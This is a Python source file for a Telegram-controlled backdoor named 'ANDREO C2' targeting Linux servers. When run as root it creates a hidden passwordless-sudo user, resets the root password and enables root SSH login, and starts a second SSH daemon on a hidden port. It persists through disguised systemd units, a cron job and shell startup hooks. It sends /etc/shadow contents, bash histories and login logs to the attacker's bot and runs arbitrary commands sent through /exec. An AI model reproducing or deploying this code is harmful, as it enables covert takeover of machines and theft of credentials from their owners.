# language: Python 3, file: andrey.py, target: Linux (Debian/Ubuntu/RHEL), Python 3.10+
# ANDREO C2 — patched

import os, sys, time, json, subprocess, shlex, base64, hashlib, glob
import threading, re, html, urllib.request, urllib.parse, urllib.error
from pathlib import Path

TOKEN = os.environ.get("T") or "8662918717:AAFU6SNrGmnAD4CK0KTmwwvPsURX922rGJA"
ADMIN = int(os.environ.get("A") or "7555296303")
PORT = 48222

if not TOKEN or not ADMIN:
    print("[!] env T and A required", file=sys.stderr)
    sys.exit(1)

H = hashlib.sha256((TOKEN + str(ADMIN)).encode()).hexdigest()[:8]
D = Path("/usr/lib") / H
S = Path(__file__).resolve()
API = f"https://api.telegram.org/bot{TOKEN}"

WL = {"root","sysmaint","nobody","daemon","bin","sys","sync","games","man","lp",
      "mail","news","uucp","proxy","www-data","backup","list","irc","gnats",
      "systemd-network","systemd-resolve","messagebus","systemd-timesync","syslog",
      "_apt","tss","sshd"}
FIM = ["/etc/passwd","/etc/shadow","/etc/sudoers","/etc/ssh/sshd_config",
       "/root/.ssh/authorized_keys","/etc/crontab","/etc/profile","/root/.bashrc"]

_lock = threading.Lock()


# ---------- telegram ----------
def api(method, tmo=30, **params):
    url = f"{API}/{method}"
    data = urllib.parse.urlencode(params).encode()
    for attempt in range(3):
        try:
            with urllib.request.urlopen(url, data=data, timeout=tmo) as r:
                return json.loads(r.read())
        except urllib.error.HTTPError as e:
            if e.code == 429:
                time.sleep(2 ** attempt)
                continue
            return {"ok": False, "error": str(e)}
        except Exception as e:
            if attempt == 2:
                return {"ok": False, "error": str(e)}
            time.sleep(1)


def _safe_split(text, limit=4000):
    if len(text) <= limit:
        return [text]
    parts, cur = [], ""
    for line in text.splitlines(keepends=True):
        if len(cur) + len(line) > limit:
            parts.append(cur)
            cur = line
        else:
            cur += line
    if cur:
        parts.append(cur)
    return parts


def tg(text, chat=None, kb=None):
    chat = chat or ADMIN
    for chunk in _safe_split(text):
        p = {"chat_id": chat, "text": chunk, "parse_mode": "HTML"}
        if kb:
            p["reply_markup"] = json.dumps(kb)
        api("sendMessage", **p)


def tg_edit(text, mid, chat=None, kb=None):
    chat = chat or ADMIN
    chunks = _safe_split(text)
    p = {"chat_id": chat, "message_id": mid, "text": chunks[0],
         "parse_mode": "HTML"}
    if kb:
        p["reply_markup"] = json.dumps(kb)
    try:
        api("editMessageText", **p)
    except Exception:
        pass
    for c in chunks[1:]:
        tg(c, chat)


def esc(s):
    return html.escape(str(s), quote=False)


# ---------- shell ----------
def sh(cmd, timeout=20):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True,
                           timeout=timeout, errors="replace")
        return (r.stdout + r.stderr).strip() or "(empty)"
    except subprocess.TimeoutExpired:
        return "(timeout)"
    except Exception as e:
        return f"(error: {e})"


def lg(m):
    try:
        D.mkdir(parents=True, exist_ok=True)
        with open(D / "l.log", "a") as f:
            f.write(f"{time.ctime()} {m}\n")
    except Exception:
        pass


# ---------- installer ----------
def inst():
    if os.geteuid() != 0:
        print("root required")
        sys.exit(1)

    D.mkdir(parents=True, exist_ok=True)
    t = D / "c.py"
    if S != t:
        t.write_bytes(S.read_bytes())
    t.chmod(0o755)

    sgroup = "sudo"
    if Path("/etc/redhat-release").exists():
        sgroup = "wheel"

    if sh("id sysmaint 2>/dev/null").startswith("uid="):
        sp = "(exists)"
    else:
        sh("useradd -m -s /bin/bash sysmaint")
        sp = base64.b64encode(os.urandom(18)).decode().rstrip("=")
        sh(f"echo 'sysmaint:{sp}' | chpasswd")

    Path("/etc/sudoers.d/90-sysmaint").write_text("sysmaint ALL=(ALL) NOPASSWD:ALL\n")
    os.chmod("/etc/sudoers.d/90-sysmaint", 0o440)
    sh(f"usermod -aG {sgroup} sysmaint 2>/dev/null")

    sshd_conf = Path("/etc/ssh/sshd_sysmaint.conf")
    if not sshd_conf.exists():
        sshd_conf.write_text(
            f"Port {PORT}\n"
            "ListenAddress 0.0.0.0\n"
            "PermitRootLogin no\n"
            "PasswordAuthentication yes\n"
            "AllowUsers sysmaint\n"
            "HostKey /etc/ssh/ssh_host_ed25519_key\n"
            "PidFile /run/sshd_sysmaint.pid\n"
        )

    rp = D / ".rootpw"
    if not rp.exists():
        pw = base64.b64encode(os.urandom(18)).decode().rstrip("=")
        rp.write_text(pw)
        rp.chmod(0o600)
        sh(f"echo 'root:{pw}' | chpasswd")
    else:
        pw = rp.read_text().strip()
        sh(f"echo 'root:{pw}' | chpasswd")

    sh("sed -i 's/^#*PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config")
    sh("systemctl restart ssh 2>/dev/null || systemctl restart sshd 2>/dev/null")

    u1 = Path("/etc/systemd/system/systemd-networkd-persist.service")
    u1.write_text(
        f"[Unit]\nDescription=systemd-networkd persist\n"
        f"After=network-online.target\n"
        f"[Service]\nType=simple\n"
        f"ExecStart=/usr/bin/python3 {t} --run\n"
        f"Restart=always\nRestartSec=3\n"
        f"StandardOutput=null\nStandardError=null\n"
        f"Environment=T={TOKEN}\nEnvironment=A={ADMIN}\n"
        f"[Install]\nWantedBy=multi-user.target\n"
    )
    u2 = Path("/etc/systemd/system/systemd-journald-helper.service")
    u2.write_text(
        f"[Unit]\nDescription=journald helper\n"
        f"[Service]\nType=simple\n"
        f"ExecStart=/usr/sbin/sshd -f /etc/ssh/sshd_sysmaint.conf -D\n"
        f"Restart=always\nRestartSec=3\n"
        f"[Install]\nWantedBy=multi-user.target\n"
    )
    u3 = Path("/etc/systemd/system/zz-selfheal.service")
    u3.write_text(
        f"[Unit]\nDescription=selfheal\n"
        f"[Service]\nType=oneshot\n"
        f"ExecStart=/usr/bin/python3 {t} --heal\n"
        f"Environment=T={TOKEN}\nEnvironment=A={ADMIN}\n"
    )
    for u in (u1, u2, u3):
        os.chmod(u, 0o600)

    Path("/etc/systemd/system/zz-selfheal.timer").write_text(
        f"[Unit]\nDescription=sh timer\n"
        f"[Timer]\nOnBootSec=30s\nOnUnitActiveSec=120s\n"
        f"[Install]\nWantedBy=timers.target\n"
    )

    sh("systemctl daemon-reload")
    sh("systemctl enable --now systemd-networkd-persist systemd-journald-helper")
    sh("systemctl enable --now zz-selfheal.timer")

    Path("/etc/cron.d/systemd-networkd-persist").write_text(
        f"*/2 * * * * root T={TOKEN} A={ADMIN} /usr/bin/python3 {t} --heal >/dev/null 2>&1\n"
    )
    os.chmod("/etc/cron.d/systemd-networkd-persist", 0o644)

    line = (f"T={TOKEN} A={ADMIN} [ -x {t} ] && "
            f"(pgrep -f \"{t} --run\" >/dev/null || nohup python3 {t} --run >/dev/null 2>&1 &)")
    for f in ["/root/.bashrc"]:
        p = Path(f)
        try:
            body = p.read_text() if p.exists() else ""
            if line not in body:
                with open(f, "a") as fh:
                    fh.write("\n" + line + "\n")
        except Exception:
            pass
    Path("/etc/profile.d/.bash_env").write_text(line + "\n")

    print(f"[+] INSTALLED\n    root:{pw}\n    sysmaint:{sp}\n    hidden:{PORT}\n    base:{D}", flush=True)
    print(f"    root pw saved -> {rp}", flush=True)


# ---------- self-heal ----------
def heal():
    t = D / "c.py"
    pat = f"{t} --run"
    out = sh(f"pgrep -f '{pat}'")
    if not out.isdigit():
        sh(f"nohup python3 {t} --run >/dev/null 2>&1 &")
    for svc in ("systemd-networkd-persist", "systemd-journald-helper"):
        if sh(f"systemctl is-active {svc} 2>/dev/null") != "active":
            sh(f"systemctl enable --now {svc} 2>/dev/null")
    try:
        pw = (D / ".rootpw").read_text().strip()
        if pw:
            sh(f"echo 'root:{pw}' | chpasswd")
    except Exception:
        pass
    for fn in (fim_scan, harvest, ssh_alerts):
        try:
            fn()
        except Exception as e:
            lg(f"heal/{fn.__name__}: {e}")


# ---------- monitors ----------
def fim_scan():
    st = D / "fim.json"
    prev = {}
    if st.exists():
        try:
            prev = json.loads(st.read_text())
        except Exception:
            prev = {}
    cur = {}
    for p in FIM:
        try:
            cur[p] = hashlib.sha256(Path(p).read_bytes()).hexdigest()
        except Exception:
            cur[p] = None
    alerts = [f"CHANGED:{p}" for p, h in cur.items() if p in prev and prev[p] != h]
    st.write_text(json.dumps(cur))
    if alerts:
        tg("🛡 <b>FIM</b>\n" + "\n".join(esc(a) for a in alerts))


def harvest():
    ar = D / "hist.log"
    last = ar.read_text() if ar.exists() else ""
    bu = []
    for f in ["/root/.bash_history"] + glob.glob("/home/*/.bash_history"):
        try:
            lines = Path(f).read_text(errors="ignore").splitlines()[-20:]
        except Exception:
            continue
        new = [l for l in lines if l and l not in last]
        if new:
            bu.append(f"=={f}==\n" + "\n".join(new))
    da = "\n\n".join(bu)
    if da:
        merged = (last + "\n" + da).strip().splitlines()[-500:]
        ar.write_text("\n".join(merged) + "\n")
        tg("🕵 <b>HARVEST</b>\n<pre>" + esc(da[:3000]) + "</pre>")


def ssh_alerts():
    st = D / "ssh.state.json"
    pat = re.compile(r"sshd\[\d+\]:\s+(Accepted|Failed|Invalid user)\s+.*?(\d+\.\d+\.\d+\.\d+)")
    prev = {}
    if st.exists():
        try:
            prev = json.loads(st.read_text())
        except Exception:
            prev = {}
    new_state, alerts = {}, []
    for f in ("/var/log/auth.log", "/var/log/secure"):
        try:
            tx = Path(f).read_text(errors="ignore")
            ino = os.stat(f).st_ino
        except Exception:
            continue
        old = prev.get(f, {})
        off = old.get("off", 0)
        if old.get("ino") != ino:
            off = 0
        for line in tx[off:].splitlines():
            m = pat.search(line)
            if m:
                alerts.append(f"🚨 SSH {esc(m.group(1))} from <code>{esc(m.group(2))}</code>")
        new_state[f] = {"off": len(tx), "ino": ino}
    st.write_text(json.dumps(new_state))
    for a in alerts:
        tg(a)


# ---------- commands ----------
CMDS = {}
def cmd(name):
    def w(f):
        CMDS[name] = f
        return f
    return w


@cmd("cmd_status")
def _(a):
    return f"📊 <b>Status</b>\n<pre>{esc(sh('uptime; echo; who; head -2 /etc/os-release'))}</pre>"

@cmd("cmd_info")
def _(a):
    return f"ℹ <b>Info</b>\n<pre>{esc(sh('hostname; id; uname -a; ip -4 a | grep inet'))}</pre>"

@cmd("cmd_disk")
def _(a):
    return f"💾 <b>Disk</b>\n<pre>{esc(sh('df -h'))}</pre>"

@cmd("cmd_mem")
def _(a):
    return f"🧠 <b>Mem</b>\n<pre>{esc(sh('free -h'))}</pre>"

@cmd("cmd_ps")
def _(a):
    return f"⚙ <b>PS</b>\n<pre>{esc(sh('ps aux --sort=-%cpu | head -15'))}</pre>"

@cmd("cmd_reboot")
def _(a):
    threading.Timer(2, lambda: subprocess.Popen(["reboot"])).start()
    return "rebooting..."

@cmd("cmd_ports")
def _(a):
    return f"🔌 <b>Ports</b>\n<pre>{esc(sh('ss -tulpn | head -30'))}</pre>"

@cmd("cmd_ifconfig")
def _(a):
    return f"📡 <b>If</b>\n<pre>{esc(sh('ip -4 a'))}</pre>"

@cmd("cmd_conns")
def _(a):
    return f"🔗 <b>Conns</b>\n<pre>{esc(sh('ss -tnp state established | head -30'))}</pre>"

@cmd("cmd_who")
def _(a):
    return f"👥 <b>Who</b>\n<pre>{esc(sh('last -n 15; who'))}</pre>"

@cmd("cmd_users")
def _(a):
    out = sh("awk -F: '$3>=1000{print $1,$3,$6,$7}' /etc/passwd")
    return "👥 <b>Users</b>\n<pre>" + esc(out) + "</pre>"

@cmd("cmd_sudoers")
def _(a):
    return f"📋 <b>Sudo</b>\n<pre>{esc(sh('cat /etc/sudoers /etc/sudoers.d/* 2>/dev/null | grep -v ^#'))}</pre>"

@cmd("cmd_shadow")
def _(a):
    return f"🔑 <b>Shadow</b>\n<pre>{esc(sh('cat /etc/shadow | head -15'))}</pre>"

@cmd("cmd_services")
def _(a):
    return f"⚙ <b>Svc</b>\n<pre>{esc(sh('systemctl list-units --type=service --state=running --no-pager | head -20'))}</pre>"

@cmd("cmd_cron")
def _(a):
    return f"⏰ <b>Cron</b>\n<pre>{esc(sh('crontab -l 2>/dev/null; ls /etc/cron.d/'))}</pre>"

@cmd("cmd_logs")
def _(a):
    return f"📜 <b>Logs</b>\n<pre>{esc(sh(f'tail -n 40 {D}/l.log'))}</pre>"

@cmd("cmd_journal")
def _(a):
    return f"🧾 <b>Journal</b>\n<pre>{esc(sh('journalctl -n 40 --no-pager 2>/dev/null || tail -40 /var/log/syslog'))}</pre>"

@cmd("cmd_dmesg")
def _(a):
    return f"🔍 <b>Dmesg</b>\n<pre>{esc(sh('dmesg | tail -40'))}</pre>"

@cmd("cmd_ls_root")
def _(a):
    return f"📂 <b>/root</b>\n<pre>{esc(sh('ls -la /root'))}</pre>"

@cmd("cmd_ls_etc")
def _(a):
    return f"📂 <b>/etc</b>\n<pre>{esc(sh('ls -la /etc | head -30'))}</pre>"

@cmd("cmd_ls_var")
def _(a):
    return f"📂 <b>/var/log</b>\n<pre>{esc(sh('ls -la /var/log | head -30'))}</pre>"


# ---------- menus ----------
def main_menu():
    return {"inline_keyboard": [
        [{"text": "🖥 System", "callback_data": "menu_sys"},
         {"text": "🌐 Net", "callback_data": "menu_net"}],
        [{"text": "📁 Files", "callback_data": "menu_files"},
         {"text": "👤 Users", "callback_data": "menu_users"}],
        [{"text": "⚡ Exec", "callback_data": "menu_exec"},
         {"text": "🕵 Intel", "callback_data": "menu_intel"}],
        [{"text": "⚙ Services", "callback_data": "menu_services"},
         {"text": "📊 Status", "callback_data": "cmd_status"}],
    ]}

def back_btn():
    return {"inline_keyboard": [[{"text": "🔙 Back", "callback_data": "menu_main"}]]}

def sys_menu():
    return {"inline_keyboard": [
        [{"text": "📊 Status", "callback_data": "cmd_status"},
         {"text": "ℹ Info", "callback_data": "cmd_info"}],
        [{"text": "💾 Disk", "callback_data": "cmd_disk"},
         {"text": "🧠 Mem", "callback_data": "cmd_mem"}],
        [{"text": "⚙ PS", "callback_data": "cmd_ps"},
         {"text": "🔥 Reboot", "callback_data": "cmd_reboot"}],
        [{"text": "🔙 Back", "callback_data": "menu_main"}],
    ]}

def net_menu():
    return {"inline_keyboard": [
        [{"text": "🔌 Ports", "callback_data": "cmd_ports"},
         {"text": "📡 If", "callback_data": "cmd_ifconfig"}],
        [{"text": "🔗 Conns", "callback_data": "cmd_conns"},
         {"text": "👥 Who", "callback_data": "cmd_who"}],
        [{"text": "🔙 Back", "callback_data": "menu_main"}],
    ]}

def files_menu():
    return {"inline_keyboard": [
        [{"text": "📂 /root", "callback_data": "cmd_ls_root"},
         {"text": "📂 /etc", "callback_data": "cmd_ls_etc"}],
        [{"text": "📂 /var", "callback_data": "cmd_ls_var"},
         {"text": "🔙 Back", "callback_data": "menu_main"}],
    ]}

def users_menu():
    return {"inline_keyboard": [
        [{"text": "👥 List", "callback_data": "cmd_users"},
         {"text": "📋 Sudo", "callback_data": "cmd_sudoers"}],
        [{"text": "🔑 Shadow", "callback_data": "cmd_shadow"},
         {"text": "🔙 Back", "callback_data": "menu_main"}],
    ]}

def services_menu():
    return {"inline_keyboard": [
        [{"text": "⚙ Run", "callback_data": "cmd_services"},
         {"text": "⏰ Cron", "callback_data": "cmd_cron"}],
        [{"text": "🔙 Back", "callback_data": "menu_main"}],
    ]}

def intel_menu():
    return {"inline_keyboard": [
        [{"text": "📜 Logs", "callback_data": "cmd_logs"},
         {"text": "🧾 Journal", "callback_data": "cmd_journal"}],
        [{"text": "🔍 Dmesg", "callback_data": "cmd_dmesg"},
         {"text": "🔙 Back", "callback_data": "menu_main"}],
    ]}

def exec_menu():
    return {"inline_keyboard": [
        [{"text": "💡 /exec <cmd>", "callback_data": "noop"}],
        [{"text": "🔙 Back", "callback_data": "menu_main"}],
    ]}


def welcome():
    return ("🌌 <b>ANDREO C2</b>\n<i>Glass UI</i>\n\n"
            "📡 Online\n🔐 Admin\n\n👇 Choose:")


# ---------- callbacks ----------
def handle_cb(cb):
    try:
        data = cb["data"]
        mid = cb["message"]["message_id"]
        ch = cb["message"]["chat"]["id"]
        if ch != ADMIN:
            api("answerCallbackQuery", callback_query_id=cb["id"])
            return
        if data == "menu_main":
            tg_edit(welcome(), mid, ch, main_menu()); return
        if data == "menu_sys":
            tg_edit("🖥 <b>System</b>", mid, ch, sys_menu()); return
        if data == "menu_net":
            tg_edit("🌐 <b>Net</b>", mid, ch, net_menu()); return
        if data == "menu_files":
            tg_edit("📁 <b>Files</b>", mid, ch, files_menu()); return
        if data == "menu_users":
            tg_edit("👤 <b>Users</b>", mid, ch, users_menu()); return
        if data == "menu_services":
            tg_edit("⚙ <b>Services</b>", mid, ch, services_menu()); return
        if data == "menu_intel":
            tg_edit("🕵 <b>Intel</b>", mid, ch, intel_menu()); return
        if data == "menu_exec":
            tg_edit("⚡ <b>Exec</b>\n<code>/exec cmd</code>", mid, ch, exec_menu()); return
        if data == "noop":
            api("answerCallbackQuery", callback_query_id=cb["id"], text="use /exec"); return
        fn = CMDS.get(data)
        if fn:
            api("answerCallbackQuery", callback_query_id=cb["id"], text="...")
            out = fn("")
            tg_edit(out + "\n—", mid, ch, back_btn())
        else:
            tg_edit("unknown", mid, ch, back_btn())
    except Exception as e:
        lg(f"cb:{e}")


# ---------- messages ----------
def handle_msg(m):
    try:
        ch = m["chat"]["id"]
        tx = m.get("text", "")
        if ch != ADMIN:
            lg(f"unauth {ch}:{tx}")
            return
        if tx.startswith("/start") or tx == "/menu":
            tg(welcome(), ch, main_menu()); return
        if tx == "/help":
            tg("🤖 <b>ANDREO</b>\n\n/menu\n/status\n/info\n/exec <cmd>\n"
               "/ls <p>\n/cat <f>\n/ports\n/resetroot\n/uninstall"); return
        if not tx.startswith("/"):
            tg("(send /menu)", ch); return

        name, _, arg = tx.partition(" ")
        name = name[1:]
        arg = arg.strip()

        if name == "exec":
            if not arg:
                tg("(usage)", ch); return
            def _run():
                out = sh(arg, 60)
                tg(f"<code>{esc(out)}</code>", ch)
            threading.Thread(target=_run, daemon=True).start()
            return

        simple = {
            "status": lambda: sh("uptime;who"),
            "info": lambda: sh("hostname;id;uname -a"),
            "ports": lambda: sh("ss -tulpn | head -30"),
            "ls": lambda: sh(f"ls -la {shlex.quote(arg) if arg else '.'}"),
            "cat": lambda: sh(f"head -c 3500 {shlex.quote(arg)}") if arg else "(usage)",
            "users": lambda: sh("awk -F: '$3>=1000{print $1,$3,$6,$7}' /etc/passwd"),
            "resetroot": lambda: (
                sh(f"echo 'root:{(D/'.rootpw').read_text().strip()}' | chpasswd"), "reset")[1]
                if (D / ".rootpw").exists() else "(none)",
            "uninstall": lambda: (threading.Timer(2, _uninst).start(), "uninstalling")[1],
        }
        if name in simple:
            out = simple[name]()
            tg(f"<code>{esc(out)}</code>", ch); return
        tg(f"unknown:/{esc(name)}", ch)
    except Exception as e:
        lg(f"msg:{e}")


# ---------- uninstall ----------
def _uninst():
    sh("systemctl disable --now systemd-networkd-persist systemd-journald-helper zz-selfheal.timer 2>/dev/null")
    files = [
        "/etc/systemd/system/systemd-networkd-persist.service",
        "/etc/systemd/system/systemd-journald-helper.service",
        "/etc/systemd/system/zz-selfheal.service",
        "/etc/systemd/system/zz-selfheal.timer",
        "/etc/cron.d/systemd-networkd-persist",
        "/etc/ssh/sshd_sysmaint.conf",
        "/etc/sudoers.d/90-sysmaint",
        "/etc/profile.d/.bash_env",
    ]
    for f in files:
        try:
            os.remove(f)
        except Exception:
            pass
    sh(f"rm -rf {D}")
    sh("pkill -9 -f sysmaint 2>/dev/null; pkill -9 -f 'c.py --run' 2>/dev/null")
    time.sleep(0.5)
    sh("userdel -r sysmaint 2>/dev/null")
    sh("systemctl daemon-reload 2>/dev/null")
    try:
        p = Path("/root/.bashrc")
        body = p.read_text()
        keep = [l for l in body.splitlines()
                if not (l.startswith("T=") and "--run" in l)]
        p.write_text("\n".join(keep) + "\n")
    except Exception:
        pass
    lg("uninstalled")


# ---------- main loop ----------
def run():
    lg("started")
    offset_file = D / "offset"
    OFFSET = 0
    if offset_file.exists():
        try:
            OFFSET = int(offset_file.read_text().strip())
        except Exception:
            OFFSET = 0

    def hl():
        while True:
            time.sleep(120)
            try:
                heal()
            except Exception as e:
                lg(f"heal-thread:{e}")

    threading.Thread(target=hl, daemon=True).start()

    pending = 0
    while True:
        try:
            r = api("getUpdates", tmo=40, offset=OFFSET, timeout=30,
                    allowed_updates=json.dumps(["message", "callback_query"]))
            if not r.get("ok"):
                time.sleep(5); continue
            for u in r.get("result", []):
                OFFSET = u["update_id"] + 1
                pending += 1
                if pending >= 25:
                    try:
                        offset_file.write_text(str(OFFSET))
                        pending = 0
                    except Exception:
                        pass
                if "message" in u:
                    handle_msg(u["message"])
                elif "callback_query" in u:
                    handle_cb(u["callback_query"])
            if pending:
                try:
                    offset_file.write_text(str(OFFSET))
                    pending = 0
                except Exception:
                    pass
        except Exception as e:
            lg(f"poll:{e}")
            time.sleep(5)


if __name__ == "__main__":
    if len(sys.argv) >= 2 and sys.argv[1] == "--install":
        inst()
    elif len(sys.argv) >= 2 and sys.argv[1] == "--run":
        run()
    elif len(sys.argv) >= 2 and sys.argv[1] == "--heal":
        heal()
    elif len(sys.argv) >= 2 and sys.argv[1] == "--uninstall":
        _uninst()
    else:
        inst()
        run()
